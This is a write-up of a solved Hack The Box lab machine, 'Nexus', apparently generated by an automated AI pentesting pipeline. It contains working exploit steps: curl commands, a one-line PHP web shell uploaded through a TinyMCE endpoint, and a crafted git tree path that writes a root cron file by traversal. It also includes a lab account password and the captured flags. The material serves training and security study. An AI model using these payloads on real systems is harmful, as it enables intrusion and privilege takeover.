# Nexus (HTB machine 948)

- **Difficulty** 41 (Easy), Linux
- **Started** 2026-11-27T07:01:52Z, IP `10.129.138.75`
- **ArTeX task** 109
- **User flag** `4e6a07e7920e6d25cd89a1f3e22652d3` — accepted
- **Root flag** `bd54ae5ee6d7460fba64588f22034a90` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 311 blobs referencing `10.129.138.75`.
- ArTeX task `109`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **medium** — Public Gitea repository admin/krayin-docker-setup on git.nexus.htb leaks the CRM database/app password <password omitted> in an earlier commit of .env; using … (finding #211, `sensitive-data-exposure`)
  - **critical** — Krayin CRM admin TinyMCE upload arbitrary PHP file → RCE (www-data) (finding #212, `Unrestricted File Upload → RCE`)
  - **critical** — Root command execution on 10.129.138.75 (Nexus) via root-run gitea-template-sync: a low-privileged Gitea user's template repo with git tree entries named '..' … (finding #213, `privilege_escalation`)
  - **critical** — Root command execution via gitea-template-sync path traversal in /etc/cron.d (jones/Gitea user -> root) (finding #214, `Local Privilege Escalation (root cron template-sync path traversal)`)

## Evidence-backed expansion

### Enumeration

- Secret source: http://git.nexus.htb/admin/krayin-docker-setup (public repo, default branch main, 2 commits), file .env at commit 1615c465b7; also reachable via GET /admin/krayin-docker-setup/raw/commit/1615c465b7/.env, GET … (finding #211)
- Leaked values: DB_USERNAME=krayin, DB_PASSWORD=<redacted> (plus deployment details: DB_HOST=krayin-mysql, DB_DATABASE=krayin, IMAP_HOST=imap.nexus.htb with IMAP_USERNAME=username1/IMAP_PASSWORD=<redacted> placeholders, docker-compose with phpMyAdmin on 8080). (finding #211)
- Credential reuse: Krayin CRM admin account j.matthew@nexus.htb (user id 1, display name james) at billing.nexus.htb; MySQL user krayin; phpMyAdmin PMA_PASSWORD. (finding #211)
- Asset(s): 10.129.138.75 — git vhost git.nexus.htb (Gitea), billing vhost billing.nexus.htb (Krayin CRM, Laravel, APP_DEBUG=true). Any other deployment built from this repository inherits the same secret. (finding #211)
- No duplicate finding exists in this task: the task's finding list contains only this record (node 1413 / record 211). (finding #211)
- Asset: nexus / 10.129.138.75, vhost billing.nexus.htb (port 80, nginx/1.24.0 Ubuntu, php-fpm 8.3). (finding #212)
- Application: Krayin CRM (Laravel) at /var/www/krayin, document root /var/www/krayin/public. (finding #212)
- Vulnerable interface: POST /admin/tinymce/upload (multipart, fields _token, file), authenticated with any admin session cookie. (finding #212)
- Storage/serving path: /var/www/krayin/storage/app/public/tinymce/<md5>.<ext>, reachable as http://billing.nexus.htb/storage/tinymce/<md5>.<ext> (public/storage is a symlink to storage/app/public). (finding #212)
- Multiple users/roles unaffected by the check: the endpoint is shared by TinyMCE across admin modules (content, configuration pages), so any authenticated admin account can reach it. (finding #212)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #211 (medium, `sensitive-data-exposure`) — Public Gitea repository admin/krayin-docker-setup on git.nexus.htb leaks the CRM database/app password <password omitted> in an earlier commit of .env; using it …**
- **Attack path:** The Gitea server at git.nexus.htb (10.129.138.75, nginx/1.24.0 front-end) serves the repository admin/krayin-docker-setup to anonymous users (private:false, anonymous permissions.pull:true). Commit 1615c465b7 of that repository contains a .env file with the live credential DB_PASSWORD=<redacted>; the credential is reused as the Krayin CRM admin password for j.matthew@nexus.htb, so an unauthenticated internet attacker can read it from Git history and log in to the CRM admin panel at billing.nexus.htb (all live-verified on 2026-11-27 against 10.129.138.75).
- **Reproduction / commands:** (1) Confirm the repository is public and the .env exists in main (password blanked there): curl -s --noproxy '*' -H 'Host: git.nexus.htb' 'http://10.129.138.75/api/v1/repos/admin/krayin-docker-setup/contents/.env?ref=main' (2) List commits and read the older commit's .env (this is the leak): curl -s --noproxy '*' -H 'Host: git.nexus.htb' 'http://10.129.138.75/api/v1/repos/admin/krayin-docker-setup/commits?limit=50' curl -s --noproxy '*' -H 'Host: git.nexus.htb' … (3) Get the CRM login page and CSRF token: <redacted> -s --noproxy '*' --resolve billing.nexus.htb:80:10.129.138.75 -c cj.txt http://billing.nexus.htb/admin/login -o login.html TOK=$(grep -oE 'name="_token" value="[^"]+"' login.html | head -1 | sed 's/.*value="//;s/"//') (4) Authenticate with the leaked password: <redacted> -s --noproxy '*' --resolve billing.nexus.htb:80:10.129.138.75 -b cj.txt -c cj.txt -D h.txt -o /dev/null -d "_token=<redacted>" http://billing.nexus.htb/admin/login → 302 with Location …

**Finding #212 (critical, `Unrestricted File Upload → RCE`) — Krayin CRM admin TinyMCE upload arbitrary PHP file → RCE (www-data)**
- **Attack path:** The Krayin CRM admin panel on billing.nexus.htb (10.129.138.75) exposes an image-upload endpoint, POST /admin/tinymce/upload, that performs no extension or MIME-type validation. A file whose original name and extension are .php is stored under the web-served directory /storage/tinymce/ and is handed to php-fpm by nginx, so the uploaded file executes as www-data on the host. This yields authenticated remote code execution (www-data → shell-equivalent), which was used to read the application .env and, via a reused password, the jones OS account and user.txt.
- **Reproduction / commands:** (1) Log in as admin and keep the session cookie (credential from finding #1413): curl -s --noproxy '*' --resolve billing.nexus.htb:80:10.129.138.75 \ TOK=$(python3 -c "import re;h=open('login.html').read();print(re.findall(r'name=\"_token\"[^>]*value=\"([^\"]+)\"',h)[0])") … (2) Grab a CSRF token from any authenticated admin form (here the configuration page) and write the payload: printf '<?php echo "PWNED:"; system($_GET["c"]); ?>' > pwn.php TOK=$(python3 -c "import … (3) Upload it with a faked image MIME type and an explicit .php filename: curl -s --noproxy '*' --resolve billing.nexus.htb:80:10.129.138.75 \ # -> {"location":"http:\/\/billing.nexus.htb\/storage\/tinymce\/<hex omitted>.php"} (4) Execute it through the returned URL: curl -s --noproxy '*' --resolve billing.nexus.htb:80:10.129.138.75 \ "http://billing.nexus.htb/storage/tinymce/<hex omitted>.php?c=id" # -> PWNED:uid=33(www-data) gid=33(www-data) groups=33(www-data)

**Finding #213 (critical, `privilege_escalation`) — Root command execution on 10.129.138.75 (Nexus) via root-run gitea-template-sync: a low-privileged Gitea user's template repo with git tree entries named '..' path-traverses the …**
- **Attack path:** The systemd timer gitea-template-sync.timer runs /etc/gitea/template-sync.py as root every minute. The script reads every Gitea repository whose template flag is true, takes the raw path of each blob from git ls-tree -r HEAD, and writes the blob to os.path.join("/home/git/template-staging/<owner>/<repo>", filepath) with no path normalization. Any authenticated Gitea user can therefore publish a repository whose tree contains a blob named ../../../../../etc/cron.d/rootme, causing root to write an attacker-controlled cron file and execute arbitrary commands as root. This was used to copy /root/root.txt to a world-readable file.
- **Reproduction / commands:** (1) Confirm the low-privilege starting point and deny a benign explanation: id -> uid=1000(jones) gid=1000(jones) groups=1000(jones),100(users) sudo -S -l -> Sorry, user jones may not run sudo on nexus. cat /root/root.txt -> Permission denied (2) Read the world-readable sync service definitions: /etc/systemd/system/gitea-template-sync.service : User=root, ExecStart=/usr/bin/python3 /etc/gitea/template-sync.py /etc/systemd/system/gitea-template-sync.timer : OnUnitActiveSec=1min and the vulnerable write in … (3) Create a repository as jones and mark it a template (Gitea API): curl -s --noproxy '*' -u 'jones:<password omitted>' -H 'Host: git.nexus.htb' \ (4) Craft a bare repo whose only tree entry is a blob literally named ../../../../../etc/cron.d/rootme holding a root cron line, then push it: payload='* * * * * root chmod 777 /root /root/root.txt; cp /root/root.txt /tmp/rflag.txt; chmod 666 /tmp/rflag.txt' export …

**Finding #214 (critical, `Local Privilege Escalation (root cron template-sync path traversal)`) — Root command execution via gitea-template-sync path traversal in /etc/cron.d (jones/Gitea user -> root)**
- **Attack path:** On 10.129.138.75 ("Nexus", Ubuntu 24.04), the root-run systemd timer gitea-template-sync.timer executes /etc/gitea/template-sync.py as User=root every minute. That script takes file paths verbatim from git ls-tree -r HEAD of every Gitea repo flagged template=true and does target = os.path.join(stage_path, filepath) → os.makedirs(...) → open(target,'wb') with no path normalization and no containment check. Because git tree entries may literally be named .., any authenticated (non-admin) Gitea user can obtain arbitrary file write as root to any path (e.g. /etc/cron.d/), and thereby root command execution. This was executed live: the root flag <hex omitted> was copied out of /root/root.txt.
- **Reproduction / commands:** (1) Create a public, empty, template-flagged repo as the low-privileged user: curl -s --noproxy '*' -H 'Host: git.nexus.htb' -H 'Content-Type: application/json' \ http://10.129.138.75/api/v1/user/repos Response: repo {"id":2,...,"name":"pwn","template":true,...}. (2) Build a bare git repo whose HEAD tree contains a blob at the literal path ../../../../../etc/cron.d/rootme (git tree entries named .. are allowed): git init -q --bare pwn.git && export GIT_DIR=$PWD/pwn.git printf '* * * * * root chmod 777 /root /root/root.txt; cp … (3) Push it into the repo created in step 1: no_proxy='*' NO_PROXY='*' git -c http.proxy= -c http.extraHeader='Host: git.nexus.htb' \ push 'http://jones:y27xb3ha%21%2174GbR@10.129.138.75/jones/pwn.git' master * [new branch] master -> master (at 07:15:41). (4) Wait ≤60 s for gitea-template-sync.timer; the root-run service writes the file outside staging (/var/log/template-sync.log is world-readable, so jones can watch it): [2026-11-27 07:16:32] Found 1 template repo(s) [2026-11-27 07:16:32] Syncing template: jones/pwn …

### Privilege escalation

- **Finding #211 (medium) — Public Gitea repository admin/krayin-docker-setup on git.nexus.htb leaks the CRM database/app password <password omitted> in an earlier commit of …:** The Gitea server at git.nexus.htb (10.129.138.75, nginx/1.24.0 front-end) serves the repository admin/krayin-docker-setup to anonymous users (private:false, anonymous permissions.pull:true). Commit 1615c465b7 of that repository contains a .env file with the live credential DB_PASSWORD=<redacted>; the credential is reused as the Krayin CRM admin password for j.matthew@nexus.htb, so an unauthenticated internet attacker can read it from Git history and log in to the CRM admin …
- **Finding #213 (critical) — Root command execution on 10.129.138.75 (Nexus) via root-run gitea-template-sync: a low-privileged Gitea user's template repo with git tree entries …:** The systemd timer gitea-template-sync.timer runs /etc/gitea/template-sync.py as root every minute. The script reads every Gitea repository whose template flag is true, takes the raw path of each blob from git ls-tree -r HEAD, and writes the blob to os.path.join("/home/git/template-staging/<owner>/<repo>", filepath) with no path normalization. Any authenticated Gitea user can therefore publish a repository whose tree contains a blob named ../../../../../etc/cron.d/rootme …
- **Finding #214 (critical) — Root command execution via gitea-template-sync path traversal in /etc/cron.d (jones/Gitea user -> root):** On 10.129.138.75 ("Nexus", Ubuntu 24.04), the root-run systemd timer gitea-template-sync.timer executes /etc/gitea/template-sync.py as User=root every minute. That script takes file paths verbatim from git ls-tree -r HEAD of every Gitea repo flagged template=true and does target = os.path.join(stage_path, filepath) → os.makedirs(...) → open(target,'wb') with no path normalization and no containment check. Because git tree entries may literally be named .., any authenticated …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 948).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=109` has status `done`, completed `2026-11-27T07:18:09.333989+00:00`.
- Findings recorded for this task: 4 (finding IDs #211, #212, #213, #214).
- Measured impact recorded in finding reports: #211: 1 of 2 discovered CRM accounts authenticates with the leaked password. j.matthew@nexus.htb → 302 Location: http://billing.nexus.htb/admin/dashboard (success); admin@nexus.htb → 302 Location: http://billing.nexus.htb/admin/login (failure). Discovered accounts: j.matthew@nexus.htb … | #212: Payload acceptance: 1 of 1 variants — one upload attempt with a single payload variant (pwn.php, Content-Type: image/png, no image magic bytes) was accepted; no extension or MIME filtering blocked anything (0 rejections observed). Execution: 1 of 1 — requesting the returned …

### Source references

- Queue entry: `notes/queue.json` (id 948, slug `nexus-948`, state `solved`, retired `true`).
- Task record: `data/tasks/109/` (173 files; task name `HTB Nexus (10.129.138.75)`).
- Local ARTEX task DB findings: #211, #212, #213, #214.
- Captured transcripts: `data/transcripts/conv-212.jsonl`, `data/transcripts/conv-213.jsonl`, `data/transcripts/conv-214.jsonl`, `data/transcripts/conv-215.jsonl`, `data/transcripts/exp109-planner.jsonl`, `data/transcripts/exp109-worker-i1408.jsonl`, `data/transcripts/exp109-worker-i1414.jsonl`, `data/transcripts/exp109-worker-i1415.jsonl`, `data/transcripts/exp109-worker-i1416.jsonl`, `data/transcripts/exp109-worker-i1422.jsonl`, `data/transcripts/exp109-worker-i1423.jsonl`, `data/transcripts/exp109-worker-i1424.jsonl`, `data/transcripts/exp109-worker-i1425.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 311 blobs referencing `10.129.138.75`.
- Historical ARTEX run log: `.work/logs/box-948.log` (main checkout).
